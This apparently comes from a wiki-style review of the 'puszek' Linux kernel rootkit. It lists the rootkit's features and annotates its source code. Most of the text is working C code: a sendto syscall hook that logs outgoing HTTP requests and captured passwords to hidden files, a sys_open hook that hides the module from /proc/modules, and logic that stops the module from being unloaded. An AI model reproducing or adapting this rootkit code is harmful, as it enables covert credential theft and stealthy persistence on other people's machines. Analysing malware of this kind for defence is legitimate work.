## Introduction

The [puszek-rootkit](https://github.com/Eterna1/puszek-rootkit) by Eterna1 is an LKM rootkit tested on 4.13.0-kali1-amd64 featuring some unusual (perhaps original) capabilities and techniques. The name of the rootkit 'puszek' appears to be the Polish word for down. 

## Community    

TODO    

## Install    

TODO

## Features    

- Hide files that ends with configured suffix.     
- Hide processes where cmdline contains defined text.     
- Intercept HTTP requests.    
- Log passwords found in HTTP requests.    
- Rootkit module is invisible in lsmod output, file /proc/modules, and directory /sys/module/.    
- Impossible to unload rootkit by rmmod command (if option UNABLE_TO_UNLOAD is set).    
- Netstat and similar tools won't see TCP connections of hidden processes.    

## Architecture   

Puszek-rootkit is a classic single .c file LKM rootkit. The lead developer of the rootkit, Eterna1 ensures that all third party code (from e.g *those* stackoverflow questions ;) is noted in the comments. Puszek has capabilities rare to find in other rootkits and achieves some common actions like module hiding in unusual ways.        
   
## Notes    

### Userspace file operations    

File operations in an LKM is something you **shouldn't** do.. You **can** do it.. But 'they' say you shouldn't! :)    

```
/*functions for r/w files copied from stackoverflow*/

struct file *file_open(const char *path, int flags, int rights)
{
    struct file *filp = NULL;
    mm_segment_t oldfs;
    int err = 0;

    oldfs = get_fs();
    set_fs(get_ds());

    filp = filp_open(path, flags, rights);
    set_fs(oldfs);
    if (IS_ERR(filp))
    {
    	err = PTR_ERR(filp);
    	return NULL;
    }
    return filp;
}

void file_close(struct file *file)
{
    if(file)
        filp_close(file, NULL);
}

int file_read(struct file *file, unsigned long long offset,
    unsigned char *data, unsigned int size)
{
    mm_segment_t oldfs;
    int ret;

    oldfs = get_fs();
    set_fs(get_ds());

    ret = vfs_read(file, data, size, &offset);

    set_fs(oldfs);
    return ret;
}

int file_write(struct file *file, unsigned long long offset,
    const unsigned char *data, unsigned int size)
{
    mm_segment_t oldfs;
    int ret;

    oldfs = get_fs();
    set_fs(get_ds());

    ret = vfs_write(file, data, size, &offset);

    set_fs(oldfs);
    return ret;
}

int file_sync(struct file *file)
{
    vfs_fsync(file, 0);
    return 0;
}

/*end of functions for r/w files copied from stackoverflow*/

```
The game plan here is to open some userspace files for logging purposes.. 

```
static void create_file(char *name)
{   
    struct file *f;
    char *path;

    mode_t old_mask = xchg(&current->fs->umask, 0);

    path = kzalloc(strlen(name) + strlen(FILE_SUFFIX) + 1, GFP_KERNEL);

    if (!path)
        return;

    strcpy(path, name);
    strcat(path, FILE_SUFFIX);

    f = file_open(path, O_CREAT, 0777);
    if (f)
        file_close(f);
    
    kfree(path);
    
    xchg(&current->fs->umask, old_mask);
}
```
Straight to the action! Open some files 777 so your rootkit can log data to them.. Who said romance is dead?

### HTTP sniffer / HTTP logger    

This is an interesting feature that is seldom seen in (public/PoC) rootkits. The implementation here is quite basic:    

```
int password_found(const char *buf, size_t size)
{
    if (strnstr(buf, "password=", size))
    	return 1;
    if (strnstr(buf, "pass=", size))
    	return 1;
    if (strnstr(buf, "haslo=", size)) //password in polish
    	return 1;
    return 0;
}

int http_header_found(const char *buf, size_t size)
{
    if (strnstr(buf, "POST /", size))
    	return 1;
    if (strnstr(buf, "GET /", size))
    	return 1;
    return 0;
}

asmlinkage long new_sys_sendto(int fd, void __user * buff_user, size_t len,
    unsigned int flags, struct sockaddr __user * addr, int addr_len)
{
    
    char *buff = kmalloc(len, GFP_KERNEL);
    if (buff == NULL)
        goto end;
        
    if(copy_from_user(buff, buff_user, len))
        goto end;
    
    
    if (password_found(buff, len))
    {
    	if(DEBUG) printk(KERN_INFO "password found\n");
    	mutex_lock(&log_mutex_pass);
    	save_to_log("passwords", buff, len);
    	mutex_unlock(&log_mutex_pass);
    }

    if (http_header_found(buff, len))
    {
    	if(DEBUG) printk(KERN_INFO "http found\n");
    	mutex_lock(&log_mutex_http);
    	save_to_log("http_requests", buff, len);
    	mutex_unlock(&log_mutex_http);
    }
    
end:
    if(buff)
        kfree(buff);

    return ref_sys_sendto(fd, buff_user, len, flags, addr, addr_len);
}
```

### Stealth    

**"..I heard everything in Linux is a file so I put most of my code in a sys_open hook.."** ;-) 

Puszek hides it's module in an unusual way. Where normally rootkits would tamper the struct module to alter the list ptrs or to zero some fields a different approach is taken here.  

```
    if (strcmp(filename, "/proc/modules") == 0)
    {
    	struct file *fake_modules = NULL;
    	struct file *real_modules = NULL;
    	mm_segment_t old_fs;
    	char *modules_buf = NULL;
    	char *rootkit, *rootkit_end;
    	char *new_path = 0;
    	long res;
    	int err = 0;

    	if(DEBUG) printk(KERN_INFO "open /proc/modules\n");

    	new_path =
    	    kzalloc(strlen("/etc/modules") + strlen(FILE_SUFFIX) + 1,
    	    GFP_KERNEL);

    	if (!new_path)
        {
            err = 1;
    		goto end1;
    	}

    	strcpy(new_path, "/etc/modules");
    	strcat(new_path, FILE_SUFFIX);

    	real_modules = file_open("/proc/modules", O_RDONLY, 0);
    	if (real_modules == NULL)
        {
    		err = 1;
    		goto end1;
    	}
    	//open files
    	fake_modules =
    	    file_open(new_path, O_WRONLY | O_CREAT | O_TRUNC, 0777);
    	if (fake_modules == NULL)
        {
    		err = 1;
    		goto end1;
    	}

    	modules_buf = read_whole_file(real_modules, NULL);
    	if (modules_buf == NULL)
        {
    		err = 1;
    		goto end1;
    	}

    	//remove rootkit from modules list
    	rootkit = strstr(modules_buf, ROOTKIT_NAME);
    	if (rootkit)	//shouldn't be NULL anyway - only if rootkit name is bad configured in #define
    	{
    		rootkit_end = rootkit;
    		while (*rootkit_end != '\n' && *rootkit_end != '\x00')	//shouldn't be \x00 anyway - only if somebody do it intentionally and change sys_open before us
    			rootkit_end++;
    		memcpy(rootkit, rootkit_end + 1, strlen(rootkit_end) + 1);	//wiping rootkit entry
    	}
    	//save modules list to fake file
    	res =
    	    file_write(fake_modules, 0, modules_buf,
    	    strlen(modules_buf));

end1:
    	file_close(fake_modules);
    	file_close(real_modules);
    	kfree(modules_buf);

    	if(err)
    	    ret = ref_sys_open(filename, flags, mode);
    	else
        {
    	    //http://stackoverflow.com/questions/7629141/allocate-user-space-memory-from-kernel
    	    old_fs = get_fs();
    	    set_fs(KERNEL_DS);
    	    //redirect open("/proc/modules") to fake file
    	    ret = ref_sys_open(new_path, flags, mode);
    	    set_fs(old_fs);
    	}
    	kfree(new_path);
        
#if UNABLE_TO_UNLOAD
    }
    else if (strncmp(filename, rootkit_path, rootkit_path_len) == 0)
    {
    	ret = -ENOENT;
#endif
    }
```
